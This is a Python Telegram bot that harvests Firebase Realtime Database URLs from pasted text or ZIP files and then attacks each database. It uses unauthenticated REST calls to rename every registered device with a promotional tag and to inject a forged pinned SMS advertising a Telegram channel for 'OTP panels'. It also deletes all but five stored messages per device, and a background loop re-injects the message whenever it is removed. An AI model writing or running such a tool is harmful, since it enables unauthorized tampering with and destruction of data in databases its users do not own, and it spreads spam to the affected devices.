import os
import sqlite3
import requests
import time
import threading
import logging
import re
import zipfile
import io
from datetime import datetime
from dotenv import load_dotenv
from functools import wraps
from flask import Flask
from telegram import Update, ParseMode
from telegram.ext import Updater, CommandHandler, MessageHandler, Filters, CallbackContext

# Load Env Variables
load_dotenv()
BOT_TOKEN = os.getenv("BOT_TOKEN")
ADMIN_IDS_STR = os.getenv("ADMIN_IDS", "")
ADMIN_IDS = [int(x.strip()) for x in ADMIN_IDS_STR.split(",") if x.strip().isdigit()]

# Constants
DEFAULT_TAG = "@FREEOTPPANNELS 🔥"
SENDER_NAME = "@FREEOTPPANNELS JOIN NOW😎"
TARGET_MSG_TEXT = "𝗝𝗢𝗜𝗡 𝗙𝗔𝗦𝗧 𝗙𝗢𝗥 𝗡𝗘𝗪 𝗢𝗧𝗣 𝗣𝗔𝗡𝗡𝗘𝗟𝗦 𝗔𝗡𝗗 𝗙𝗥𝗘𝗦𝗛 𝗙𝗜𝗥𝗘𝗕𝗔𝗦𝗘 𝗙𝗔𝗦𝗧🔥\n\n\n👉 https://t.me/+3p5F9JVFaAA1MzBl 👈"
TARGET_LINK_KEY = "3p5F9JVFaAA1MzBl"
DEFAULT_INTERVAL_MIN = 30
FIREBASE_REGEX = r'https?://[a-zA-Z0-9_-]+\.(?:firebaseio\.com|firebasedatabase\.app)'

logging.basicConfig(format='%(asctime)s - %(name)s - %(levelname)s - %(message)s', level=logging.INFO)
logger = logging.getLogger(__name__)

# ==========================================
# 🌐 DUMMY WEB SERVER (For Render Web Service)
# ==========================================
app = Flask(__name__)

@app.route('/')
def home():
    return "Bot is running successfully!"

def run_web_server():
    port = int(os.environ.get("PORT", 8080))
    app.run(host='0.0.0.0', port=port)

# ==========================================
# 🗄️ DATABASE SETUP (SQLite)
# ==========================================
def init_db():
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS firebases
                 (id INTEGER PRIMARY KEY AUTOINCREMENT, url TEXT UNIQUE, auth TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS settings
                 (key TEXT PRIMARY KEY, value TEXT)''')
    c.execute("INSERT OR IGNORE INTO settings (key, value) VALUES ('tag', ?)", (DEFAULT_TAG,))
    c.execute("INSERT OR IGNORE INTO settings (key, value) VALUES ('interval', ?)", (str(DEFAULT_INTERVAL_MIN),))
    conn.commit()
    conn.close()

def get_setting(key):
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    c.execute("SELECT value FROM settings WHERE key=?", (key,))
    res = c.fetchone()
    conn.close()
    return res[0] if res else None

def set_setting(key, value):
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    c.execute("INSERT OR REPLACE INTO settings (key, value) VALUES (?, ?)", (key, str(value)))
    conn.commit()
    conn.close()

# ==========================================
# 🔒 ADMIN CHECK
# ==========================================
def restricted(func):
    @wraps(func)
    def wrapped(update: Update, context: CallbackContext, *args, **kwargs):
        user_id = update.effective_user.id
        if user_id not in ADMIN_IDS:
            update.message.reply_text("⛔ **Unauthorized!** You are not an admin.")
            return
        return func(update, context, *args, **kwargs)
    return wrapped

# ==========================================
# 🔥 FIREBASE CORE LOGIC (With Callback)
# ==========================================
def generate_payload():
    now = int(time.time() * 1000)
    pin_ts = now + (48 * 3600 * 1000)
    d = datetime.fromtimestamp(pin_ts / 1000.0)
    dateStr = d.strftime("%d-%m-%Y | %I:%M:%S %p")
    return {
        "message": TARGET_MSG_TEXT, "body": TARGET_MSG_TEXT, "text": TARGET_MSG_TEXT, "msg": TARGET_MSG_TEXT,
        "sender": SENDER_NAME, "from": SENDER_NAME, "address": SENDER_NAME, "number": SENDER_NAME,
        "direction": 'in', "type": 'inbox', "isSended": True, "read": False,
        "dateTime": dateStr, "datetime": dateStr, "timestamp": pin_ts, "time": pin_ts, 
        "receivedTime": pin_ts, "createdAt": pin_ts, "ts": pin_ts,
        "id": pin_ts, "pinned": True, "isPinned": 1
    }

def process_firebase(url, auth, tag, progress_callback=None):
    auth_q = f"?auth={auth}" if auth else ""
    dev_paths = ['clients', 'devices', 'users', 'androidDevices']
    stats = {"devices": 0, "updated": 0, "messages_added": 0, "messages_deleted": 0, "errors": []}

    for path in dev_paths:
        try:
            res = requests.get(f"{url}/{path}.json?shallow=true{auth_q}", timeout=10)
            if res.status_code != 200:
                continue
            data = res.json()
            if not data: continue
            
            devices = list(data.keys())
            stats["devices"] = len(devices)
            if stats["devices"] == 0: continue
            
            for index, dev_id in enumerate(devices):
                # 1. Tag Update
                tag_data = {
                    "name": tag, "deviceName": tag, "model": tag, 
                    "phoneName": tag, "customName": tag, "network": tag,
                    "carrier": tag, "operator": tag, "info": {"name": tag, "deviceName": tag, "network": tag}
                }
                requests.patch(f"{url}/{path}/{dev_id}.json{auth_q}", json=tag_data, timeout=10)
                stats["updated"] += 1

                # 2. Check & Inject Messages
                msg_paths = [f"messages/{dev_id}", f"sms/{dev_id}", f"inbox/{dev_id}"]
                for m_path in msg_paths:
                    m_res = requests.get(f"{url}/{m_path}.json{auth_q}", timeout=10)
                    if m_res.status_code == 200 and m_res.json():
                        msgs = m_res.json()
                        has_target_msg = False
                        
                        for key, val in msgs.items():
                            if isinstance(val, dict):
                                msg_text = str(val.get('message', '')) + str(val.get('body', '')) + str(val.get('text', ''))
                                if TARGET_LINK_KEY in msg_text:
                                    has_target_msg = True
                                    break
                        
                        if not has_target_msg:
                            payload = generate_payload()
                            pin_key = f"~pin_{int(time.time())}_{int(time.time()*1000)%1000}"
                            requests.put(f"{url}/{m_path}/{pin_key}.json{auth_q}", json=payload, timeout=10)
                            stats["messages_added"] += 1
                            
                        # Delete Old Messages (Keep max 5)
                        real_keys = [k for k in msgs.keys() if not k.startswith('~pin_')]
                        if len(real_keys) > 5:
                            real_keys.sort()
                            to_delete = real_keys[:-5]
                            for k in to_delete:
                                requests.delete(f"{url}/{m_path}/{k}.json{auth_q}", timeout=10)
                                stats["messages_deleted"] += 1
                        break
                
                # Progress Callback
                if progress_callback:
                    progress_callback(index + 1, stats["devices"])
                    
            break # Move to next DB if devices found
        except Exception as e:
            stats["errors"].append(f"Error on {url}: {str(e)[:50]}")
            logger.error(f"Error processing {url}/{path}: {e}")
            
    if stats["devices"] == 0:
        stats["errors"].append(f"No devices found in {url}")
        
    return stats

# ==========================================
# ⏱️ BACKGROUND SCHEDULER (Auto-Check)
# ==========================================
def background_worker(bot):
    while True:
        try:
            tag = get_setting('tag')
            interval_mins = int(get_setting('interval'))
            
            conn = sqlite3.connect('firebase_manager.db')
            c = conn.cursor()
            c.execute("SELECT url, auth FROM firebases")
            dbs = c.fetchall()
            conn.close()
            
            for url, auth in dbs:
                auth_val = auth if auth != "None" and auth != "" else None
                stats = process_firebase(url, auth_val, tag)
                
                if stats["messages_added"] > 0:
                    short_url = url.replace('https://', '').split('.')[0]
                    msg = f"🚨 **ALERT:** Kisi ne aapka message delete kiya tha!\n🌐 DB: `{short_url}`\n📩 Wapas se **{stats['messages_added']}** devices par pin kar diya gaya hai."
                    for admin in ADMIN_IDS:
                        try: bot.send_message(chat_id=admin, text=msg, parse_mode=ParseMode.MARKDOWN)
                        except: pass
        except Exception as e:
            logger.error(f"Scheduler Error: {e}")
        time.sleep(interval_mins * 60)

# ==========================================
# ⚡ INSTANT PROCESSING & LIVE TRACKER
# ==========================================
def process_new_urls_instant(bot, chat_id, urls_to_process):
    if not urls_to_process:
        return
        
    total_dbs = len(urls_to_process)
    status_msg = bot.send_message(chat_id, f"🚀 **Live Process Started for {total_dbs} DBs...**\n\nPlease wait...", parse_mode=ParseMode.MARKDOWN)
    
    tag = get_setting('tag')
    total_devs = 0
    total_pinned = 0
    all_errors = []
    
    def start_processing():
        nonlocal total_devs, total_pinned
        last_edit_time = 0
        
        for db_index, (url, auth) in enumerate(urls_to_process, 1):
            auth_val = auth if auth != "None" and auth != "" else None
            short_url = url.replace('https://', '').split('.')[0]
            
            # Callback to update live progress per device
            def update_progress(current_dev, total_dev):
                nonlocal last_edit_time, total_devs
                # Update every 2 seconds or on last device to avoid Telegram rate limits
                if time.time() - last_edit_time > 2.0 or current_dev == total_dev:
                    text = (
                        f"⚡ **Live Processing...**\n\n"
                        f"🌐 DB: `{short_url}` ({db_index}/{total_dbs})\n"
                        f"📱 Device: **{current_dev}/{total_dev}**\n"
                        f"📩 Total Pinned (All DBs): **{total_pinned}**\n"
                        f"⚠️ Issues: {len(all_errors)}"
                    )
                    try:
                        bot.edit_message_text(text=text, chat_id=chat_id, message_id=status_msg.message_id, parse_mode=ParseMode.MARKDOWN)
                    except: pass
                    last_edit_time = time.time()
            
            stats = process_firebase(url, auth_val, tag, progress_callback=update_progress)
            total_devs += stats["devices"]
            total_pinned += stats["messages_added"]
            if stats["errors"]:
                all_errors.extend(stats["errors"])
                
        # Final Summary
        error_text = ""
        if all_errors:
            error_text = "\n\n⚠️ **Issues Found:**\n" + "\n".join(all_errors[:5])
            if len(all_errors) > 5:
                error_text += f"\n...and {len(all_errors)-5} more."
                
        final_text = (
            f"✅ **Live Process Completed!**\n\n"
            f"🌐 Total DBs Processed: **{total_dbs}**\n"
            f"📱 Total Devices Found: **{total_devs}**\n"
            f"📩 Total Messages Pinned: **{total_pinned}**\n"
            f"{error_text}"
        )
        try:
            bot.edit_message_text(text=final_text, chat_id=chat_id, message_id=status_msg.message_id, parse_mode=ParseMode.MARKDOWN)
        except: pass

    # Run in background thread so bot doesn't freeze
    threading.Thread(target=start_processing).start()

# ==========================================
# 🤖 HELPER FUNCTIONS FOR URL EXTRACTION
# ==========================================
def extract_and_save_urls(text):
    urls = re.findall(FIREBASE_REGEX, text)
    if not urls: return []
    
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    new_added_urls = []
    for url in set(urls):
        url = url.rstrip('/')
        try:
            c.execute("INSERT INTO firebases (url, auth) VALUES (?, ?)", (url, None))
            new_added_urls.append((url, None))
        except sqlite3.IntegrityError:
            pass # Already exists
    conn.commit()
    conn.close()
    return new_added_urls

# ==========================================
# 🤖 TELEGRAM BOT COMMANDS
# ==========================================
@restricted
def start(update: Update, context: CallbackContext):
    msg = (
        "👑 **Firebase Manager Bot (Admin)**\n\n"
        "➡️ **ZIP bhejein** - Auto extract URLs from zip\n"
        "➡️ **Text bhejein** - Auto extract URLs from text\n"
        "➡️ `/addfb <url> | <auth>` - Add manually\n"
        "➡️ `/stats` - Show total devices & online stats\n"
        "➡️ `/settag <tag>` - Set custom name/tag\n"
        "➡️ `/settime <mins>` - Set check interval\n"
        "➡️ `/checknow` - Force check immediately\n"
        "➡️ `/listfb` - Show saved DBs"
    )
    update.message.reply_text(msg, parse_mode=ParseMode.MARKDOWN)

@restricted
def handle_text(update: Update, context: CallbackContext):
    text = update.message.text
    new_urls = extract_and_save_urls(text)
    if new_urls:
        update.message.reply_text(f"✅ **{len(new_urls)}** naye URLs mile. Live process shuru ho raha hai...")
        process_new_urls_instant(context.bot, update.effective_chat.id, new_urls)
    else:
        update.message.reply_text("❌ Koi naya valid Firebase URL nahi mila (ya pehle se saved hai).")

@restricted
def handle_zip(update: Update, context: CallbackContext):
    status_msg = update.message.reply_text("📥 ZIP download ho rahi hai, please wait...")
    file = update.message.document
    new_file = context.bot.get_file(file.file_id)
    downloaded_file = new_file.download_as_bytearray()
    
    try:
        with zipfile.ZipFile(io.BytesIO(downloaded_file)) as z:
            new_urls = []
            for filename in z.namelist():
                if filename.endswith(('.txt', '.json', '.csv', '.html')):
                    with z.open(filename) as f:
                        content = f.read().decode('utf-8', errors='ignore')
                        new_urls.extend(extract_and_save_urls(content))
            
            if new_urls:
                context.bot.edit_message_text(f"✅ ZIP se **{len(new_urls)}** naye URLs mile. Live process shuru...", chat_id=update.effective_chat.id, message_id=status_msg.message_id)
                process_new_urls_instant(context.bot, update.effective_chat.id, new_urls)
            else:
                context.bot.edit_message_text("❌ ZIP mein koi naya Firebase URL nahi mila.", chat_id=update.effective_chat.id, message_id=status_msg.message_id)
    except Exception as e:
        context.bot.edit_message_text(f"❌ ZIP error: {str(e)}", chat_id=update.effective_chat.id, message_id=status_msg.message_id)

@restricted
def add_fb(update: Update, context: CallbackContext):
    text = update.message.text.replace('/addfb', '').strip()
    if not text: return update.message.reply_text("❌ Use: `/addfb <url> | <auth>`")
    
    if '|' in text:
        url, auth = text.split('|', 1)
        url, auth = url.strip(), auth.strip()
    else:
        url, auth = text, None
        
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    try:
        c.execute("INSERT INTO firebases (url, auth) VALUES (?, ?)", (url, auth))
        conn.commit()
        update.message.reply_text(f"✅ **Added:** `{url}`\nLive process shuru ho raha hai...")
        process_new_urls_instant(context.bot, update.effective_chat.id, [(url, auth)])
    except sqlite3.IntegrityError:
        update.message.reply_text("⚠️ URL already exists.")
    finally:
        conn.close()

@restricted
def stats_command(update: Update, context: CallbackContext):
    update.message.reply_text("📊 **Stats nikal rahe hain, thoda wait karein...**")
    # ... (Same stats logic as before)
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    c.execute("SELECT url, auth FROM firebases")
    dbs = c.fetchall()
    conn.close()
    total_dbs = len(dbs)
    total_devs = 0
    total_online = 0
    for url, auth in dbs:
        auth_q = f"?auth={auth}" if auth else ""
        try:
            res = requests.get(f"{url}/clients.json{auth_q}", timeout=5)
            if res.status_code == 200 and res.json():
                devs = res.json()
                total_devs += len(devs)
                for d in devs.values():
                    if isinstance(d, dict):
                        status = str(d.get('status', '')) + str(d.get('isOnline', '')) + str(d.get('online', ''))
                        if 'true' in status.lower() or 'online' in status.lower() or '1' in status:
                            total_online += 1
        except: pass
            
    msg = (
        f"📊 **Live Firebase Stats**\n\n"
        f"🌐 Total Databases: **{total_dbs}**\n"
        f"📱 Total Devices: **{total_devs}**\n"
        f"🟢 Online Devices: **{total_online}**\n"
        f"🔴 Offline Devices: **{total_devs - total_online}**"
    )
    update.message.reply_text(msg, parse_mode=ParseMode.MARKDOWN)

@restricted
def check_now(update: Update, context: CallbackContext):
    update.message.reply_text("🔄 **Forcing manual check...** Live updates incoming.")
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    c.execute("SELECT url, auth FROM firebases")
    dbs = c.fetchall()
    conn.close()
    
    if not dbs: return update.message.reply_text("No DBs saved.")
    
    process_new_urls_instant(context.bot, update.effective_chat.id, dbs)

@restricted
def list_fb(update: Update, context: CallbackContext):
    conn = sqlite3.connect('firebase_manager.db')
    c = conn.cursor()
    c.execute("SELECT url, auth FROM firebases")
    dbs = c.fetchall()
    conn.close()
    if not dbs: return update.message.reply_text("No databases saved.")
    msg = f"📁 **Total DBs: {len(dbs)}**\n\n"
    for idx, (url, auth) in enumerate(dbs, 1):
        msg += f"{idx}. `{url}` {'🔑' if auth else ''}\n"
    update.message.reply_text(msg[:4000], parse_mode=ParseMode.MARKDOWN)

@restricted
def set_tag(update: Update, context: CallbackContext):
    tag = update.message.text.replace('/settag', '').strip()
    if not tag: return update.message.reply_text("❌ Provide a tag.")
    set_setting('tag', tag)
    update.message.reply_text(f"✅ Tag set to: `{tag}`", parse_mode=ParseMode.MARKDOWN)

@restricted
def set_time(update: Update, context: CallbackContext):
    try:
        mins = int(update.message.text.replace('/settime', '').strip())
        set_setting('interval', mins)
        update.message.reply_text(f"⏱ Interval updated to **{mins} minutes**.")
    except ValueError:
        update.message.reply_text("❌ Provide a valid number.")


# ==========================================
# 🚀 MAIN
# ==========================================
def main():
    init_db()
    threading.Thread(target=run_web_server, daemon=True).start()
    
    updater = Updater(BOT_TOKEN, use_context=True)
    dp = updater.dispatcher
    
    threading.Thread(target=background_worker, args=(updater.bot,), daemon=True).start()
    
    dp.add_handler(CommandHandler("start", start))
    dp.add_handler(CommandHandler("addfb", add_fb))
    dp.add_handler(CommandHandler("stats", stats_command))
    dp.add_handler(CommandHandler("listfb", list_fb))
    dp.add_handler(CommandHandler("settag", set_tag))
    dp.add_handler(CommandHandler("settime", set_time))
    dp.add_handler(CommandHandler("checknow", check_now))
    
    dp.add_handler(MessageHandler(Filters.document.mime_type("application/zip"), handle_zip))
    dp.add_handler(MessageHandler(Filters.text & ~Filters.command, handle_text))
    
    print("🤖 Bot is running with Live Progress & Instant Processing...")
    updater.start_polling()
    updater.idle()

if __name__ == '__main__':
    main()
